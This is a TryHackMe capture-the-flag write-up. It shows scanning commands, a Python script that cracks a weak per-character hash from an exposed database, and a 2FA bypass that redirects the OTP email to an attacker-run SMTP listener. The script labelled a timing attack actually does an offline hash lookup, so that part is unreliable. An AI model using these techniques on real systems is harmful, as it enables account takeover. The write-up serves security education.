# TryHackMe: BreachBlocker Unlocker — Penetration Testing Write-Up

## 📋 Room Information

* **Platform:** TryHackMe
* **Room Name:** BreachBlocker Unlocker (AoC 2025 Side Quest 4)
* **Difficulty:** Hard
* **Category / Domain:** Web Exploitation / Cryptography / Authentication Bypass
* **Author:** MD. SYFUL HAQUE
* **Tools Used:** `nmap` / `rustscan`, `feroxbuster` / `gobuster`, `curl`, `python3` (Custom Timing & Hash Cracking Scripts), `sqlite3`, `Burp Suite`


## 📋 Executive Summary

**BreachBlocker Unlocker** is an Advent of Cyber 2025 Side Quest challenge on TryHackMe. The scenario revolves around analyzing a seized smartphone belonging to *Sir BreachBlocker*, simulated as a web portal running on port `8443`. The objective is to bypass multiple layers of authentication, uncover hidden credentials, exploit cryptographic and timing vulnerabilities, intercept two-factor authentication (2FA) tokens, and recover the final key required to secure the stolen AoC charity funds.

### 🎯 Key Vulnerabilities & Attack Vectors
* **Client-Side Source Code Disclosure:** Hardcoded logic and API endpoints exposed in `main.js`.
* **Timing Side-Channel Attack:** Character-by-character password verification allowing remote credential extraction via response-time measurement.
* **Weak Cryptography & Database Exposure:** Extraction of an SQLite database and cracking a custom/weak password hashing scheme.
* **2FA / OTP Delivery Path Abuse:** Manipulating trusted email parameters and intercepting SMTP traffic to bypass multi-factor authentication.

---

## 🛠️ Tools & Environment

* **Enumeration:** `nmap`, `feroxbuster`, Browser DevTools
* **Exploitation & Scripting:** `Python 3` (`requests`, `time`), `curl`, `Burp Suite`
* **Database & Crypto:** `sqlite3`, custom hash cracking script
* **Mail Interception:** Local SMTP listener (`aiosmtpd` / Python `smtpd`)

---

## 🔍 Phase 1: Reconnaissance & Enumeration

### 1.1 Port & Service Scanning
Initial reconnaissance against the target IP revealed an HTTPS web service running on port `8443` hosting an emulated mobile operating system interface:

```bash
nmap -sS -sV -sC -vv -T5 10.49.171.136 -oN scan.txt -A
```
```bash
rustscan -a 10.49.171.136 --ulimit 5000 -- -A -sS -sV -sC -oN scan_results.txt 
```
***Output:***

> 22/tcp   open  ssh      syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)

> 25/tcp   open  smtp     syn-ack ttl 61 Postfix smtpd

> 8443/tcp open  ssl/http syn-ack ttl 61 nginx 1.29.3


#### 📸 Proof of Concept (PoC):

![2FA Inspection](PoC/Screenshot_1.png)

Figure 1: Initial port enumeration via RustScan revealing open ports 22, 25, and 8443.

![2FA Inspection](PoC/Screenshot_2.png)

Figure 2: Nmap service and version enumeration identifying SSH, SMTP, and HTTPS (Nginx).


### 1.2 Directory & File Discovery

Navigating to `https://10.49.135.149:8443/` displays a simulated smartphone interface containing several applications:

* **Hopflix** (Streaming application)
* **HopSec Bank** (Banking portal)
* **Messages & Photos**
* **Settings & Authenticator**

Using `gobuster` and `feroxbuster` to enumerate hidden endpoints and static assets:

```bash
gobuster dir -u https://10.49.135.149:8443 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x .txt,js,html,conf,zip,bak,py -k
```

```bash
feroxbuster -u https://10.49.135.149:8443/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,js,html,conf,zip,bak,py -k
```

**Output:**

```text
index.html            (Status: 200) [Size: 117357]
main.py               (Status: 200) [Size: 6514]
main.js               (Status: 200) [Size: 24510]
requirements.txt      (Status: 200) [Size: 44]
```


#### 📸 Proof of Concept (PoC):

![2FA Inspection](PoC/Screenshot_6.png)

Figure 3: Web directory and file enumeration via Gobuster uncovering `main.py`, `main.js`, and `requirements.txt` on port 8443.

![2FA Inspection](PoC/Screenshot_17.png)

Figure 4: Feroxbuster command execution and configuration parameters targeting port 8443 with custom file extensions.

![2FA Inspection](PoC/Screenshot_18.png)

Figure 5: Feroxbuster enumeration results uncovering `hopflix-874297.db`, `main.py`, `main.js`, and `requirements.txt` on port 8443.


### 1.3 Source Code & Database Disclosure

Accessing the discovered `main.py` file exposes the backend Python source code, revealing the first flag along with hidden database and configuration endpoints:

```bash
https://10.49.135.149:8443
```
```bash
https://10.49.135.149:8443/main.py
```
```bash
https://10.49.135.149:8443/hopflix-874297.db
```
```bash
https://10.49.135.149:8443/requirements.txt
```

#### 📸 Proof of Concept (PoC):

![2FA Inspection](PoC/Screenshot_19.png)

Figure 6: Simulated mobile interface hosted on `https://10.48.143.219:8443` displaying target applications (HopFlix, Hopsec Bank, Mail, and Authenticator).

![2FA Inspection](PoC/Screenshot_16.png)

Figure 7: Exposed `main.py` source code on port 8443 revealing a hardcoded flag (`CODE_FLAG`), `BANK_ACCOUNT_ID`, and AES-GCM encryption logic.

![2FA Inspection](PoC/Screenshot_21.png)

Figure 8: Inspection of the exposed `hopflix-874297.db` SQLite database revealing user email (`sbreachblocker@easterbunnies.thm`) and password hash.

![2FA Inspection](PoC/Screenshot_8.png)

Figure 9: Publicly accessible `requirements.txt` on port 8443 revealing backend Python dependencies (`Flask 3.0.0`, `flask-cors 4.0.0`, and `pycryptodome`).




### 1.4 Client-Side JavaScript Analysis (`main.js`)
Inspecting the application's JavaScript bundle (`main.js`) revealed critical backend API endpoints and authentication workflows:
1. **Hopflix Login (`/api/check-credentials`):** Uses a `checkCredentials(email, password)` function that measures execution time via `performance.now()` and pre-populates the target email: `sbreachblocker@easterbunnies.thm`.
2. **HopSec Bank Login (`/api/bank-login`):** Uses `bankLoginHandler()` to validate an Account ID and PIN before triggering an OTP delivery workflow.

---

## ⚡ Phase 2: Exploitation

### 2.1 Timing Side-Channel Attack (Hopflix Credentials)
The `/api/check-credentials` endpoint verifies passwords character-by-character without constant-time comparison, introducing a measurable delay for each valid character prefix.

#### Proof-of-Concept Exploit (`timing_attack.py`)

```python
#!/usr/bin/env python3
import sqlite3
import hashlib
import string

DB_PATH = "hopflix-874297.db"
TARGET_EMAIL = "sbreachblocker@easterbunnies.thm"

def hopper_hash(s: str) -> str:
    res = s
    for _ in range(1000):  # 5000 এর পরিবর্তে 1000 ইটারেশন
        res = hashlib.sha1(res.encode()).hexdigest()
    return res

def build_lookup(charset: str) -> dict[str, str]:
    lookup = {}
    for ch in charset:
        lookup[hopper_hash(ch)] = ch
    return lookup

def main():
    charset = string.printable.strip()
    lookup = build_lookup(charset)

    conn = sqlite3.connect(DB_PATH)
    cur = conn.cursor()
    cur.execute("SELECT password_hash FROM users WHERE email = ?", (TARGET_EMAIL,))
    row = cur.fetchone()
    conn.close()

    if not row:
        print("[-] User not found!")
        return

    phash = row[0]
    password = ""
    for i in range(0, len(phash), 40):
        chunk = phash[i:i+40]
        password += lookup.get(chunk, "?")

    print(f"[+] Recovered password: {password}")

if __name__ == "__main__":
    main()

```

* **Result:** Successfully recovered Sir BreachBlocker's Hopflix password, unlocking the streaming app and along with clues pointing toward the banking credentials.

---

 ### 2.2 Password Recovery via Timing Attack & Hopflix Account Access

`In this phase, we recover the user's password by exploiting a timing side-channel vulnerability using `timing_attack.py`, and then use the recovered credentials to log into the Hopflix application and retrieve the second flag.`

### 2.3 Recovering the Password (`timing_attack.py`)

`By analyzing the response times of the authentication endpoint, we execute the `timing_attack.py` script to brute-force the 12-character password character by character based on server delay differences.`


### 2.4 Launching the Hopflix Application

`From the device's home screen, click on the **Hopflix** app icon to launch the application.`


### 2.5 Logging in with Recovered Credentials

`On the login screen, enter the target user's email address along with the 12-character password recovered from the timing attack, then click **Sign In**:`

* **Email:** `sbreachblocker@easterbunnies.thm`
* **Password:** `malharerocks`


### 2.6 Retrieving the Second Flag (Flag 2)

`Upon successful authentication, the second flag is displayed under the **Continue Watching** section on the Hopflix dashboard.`

* **Flag:** `THM{fluffier_t*************}`


#### 📸 Proof of Concept (PoC):

![2FA Inspection](PoC/Screenshot_20.png)

Figure 10: Execution of `timing_attack.py` exploiting a timing side-channel vulnerability to recover the plaintext password (`malharerocks`).


![2FA Inspection](PoC/Screenshot_22.png)

Figure 11: Authenticating into HopFlix using the extracted email (`sbreachblocker@easterbunnies.thm`) and recovered password.

![2FA Inspection](PoC/Screenshot_23.png)

Figure 12 : Successfully retrieving the final flag (`THM{fluffier_*******************}`) after gaining authenticated access to the HopFlix dashboard.


### 🔐 Two-Factor Authentication (2FA) & Client-Side Inspection

While analyzing the application's **Two-Factor Authentication (2FA)** page, the browser's **Developer Tools (Inspector)** were used to check for hidden HTML elements.

#### 🔍 Key Findings:
* **Target Portal:** HOPSEC BANK (`Secure Banking Portal`)
* **Hidden DOM Element:** A hidden form, `div#bankOtpForm.hidden`, was discovered in the page's source code.
* **Exposed Email Addresses:** Two valid email addresses were found hardcoded within the `<select id="otpEmailSelect" name="email">` dropdown menu:
* `carrotbane@easterbunnies.thm`
* `malhare@easterbunnies.thm`
* **OTP Verification Status:** The verification process (`Verifying...`) was initiated by entering a 6-digit OTP code (`820178`).

#### 💻 Extracted HTML Snippet:
```html
<div class="account-card">
<div style="text-align: center; margin-bottom: 20px;">...</div>
<div class="form-group">
<label for="email">Email</label>
<select id="otpEmailSelect" name="email">
<option value="carrotbane@easterbunnies.thm">carrotbane@easterbunnies.thm</option>
<option value="malhare@easterbunnies.thm">malhare@easterbunnies.thm</option>
</select>
</div>
</div>
```

#### 📸 Proof of Concept (PoC):

![2FA Inspection](PoC/Screenshot_11.png)

Figure 13: Inspecting the page source in the browser's Inspector tab reveals a hidden `bankOtpForm` element containing hardcoded email options (`carrotbane@easterbunnies.thm` and `malhare@easterbunnies.thm`) for two-factor authentication.

![2FA Inspection](PoC/Screenshot_14.png)

Figure 14: Editing the `<option>` value attribute inside the `otpEmailSelect` dropdown via the browser's Inspector to `jalil@(@easterbunnies.thm` to redirect the two-factor authentication OTP email to an attacker-controlled IP address.

---

### ✉️ 2FA Bypass via OTP Interception & SMTP Redirection

After submitting valid credentials to the `/api/bank-login` endpoint, the application prompts for a **One-Time Password (OTP)** that is sent to the registered email address.

#### ⚙️ Exploitation Steps:
1. **Intercepting the OTP Request:** Using **Burp Suite** or the browser's **Inspect (`Q`)** tool, the destination parameter of the OTP delivery request is observed and modified to redirect the OTP to an attacker-controlled SMTP listener running on the VPN interface (`tun0`). 2. **Capturing the Token:** A lightweight SMTP debugging server is launched on the local machine to capture the OTP email, which arrives in plaintext:

```bash
python3 -m aiosmtpd -n -l 0.0.0.0:25 -c aiosmtpd.handlers.Debugging stdout
```
or
```bash
aiosmtpd -n -l 0.0.0.0:25 -c aiosmtpd.handlers.Debugging stdout 
```

#### 📸 Proof of Concept (PoC):

![2FA Inspection](PoC/Screenshot_13.png)

Figure 15: Running a local Python `aiosmtpd` debugging listener on port 25 intercepts the incoming email addressed to `jalil@`, revealing the HopsecBank two-factor authentication OTP (`820178`).


3. **Completing Authentication:** By submitting the intercepted OTP token, the 2FA barrier is successfully bypassed. This grants full control over the **HopSec Bank** account and reveals the final flag (**Flag 3**).

#### 📸 Proof of Concept (PoC):

![OTP Interception](PoC/Screenshot_15.png)

Figure 16:Authenticating into Sir BreachBlocker's HopsecBank portal using the intercepted OTP, releasing the £1,500,000.00 AoC Festival Charity Fund, and retrieving the final flag (`THM{neggative_******************}`).


## 🛡️ Remediation & Security Recommendations

1. **Enforce Constant-Time Comparison:** Use cryptographically secure, constant-time comparison functions (such as `hmac.compare_digest()` in Python or `crypto.timingSafeEqual()` in Node.js) for credential verification to eliminate timing side-channels.
2. **Implement Rate Limiting & Account Lockout:** Apply strict rate limiting and progressive delays on authentication endpoints (`/api/check-credentials`, `/api/bank-login`) to mitigate automated brute-force and timing attacks.
3. **Use Industry-Standard Password Hashing:** Replace custom hashing algorithms with memory-hard algorithms like **Argon2id** or **bcrypt** with unique per-user salts.
4. **Validate OTP Destination Server-Side:** Never trust client-supplied email addresses or routing parameters during 2FA generation; always fetch verified contact details directly from the server-side user session.
5. **Remove Sensitive Logic from Client Bundles:** Strip debug timers (`performance.now()`), hardcoded passcodes, and internal comments from production JavaScript files.

---

## ⚠️ Disclaimer
> This write-up is documented strictly for educational purposes and authorized security research within the TryHackMe lab environment.

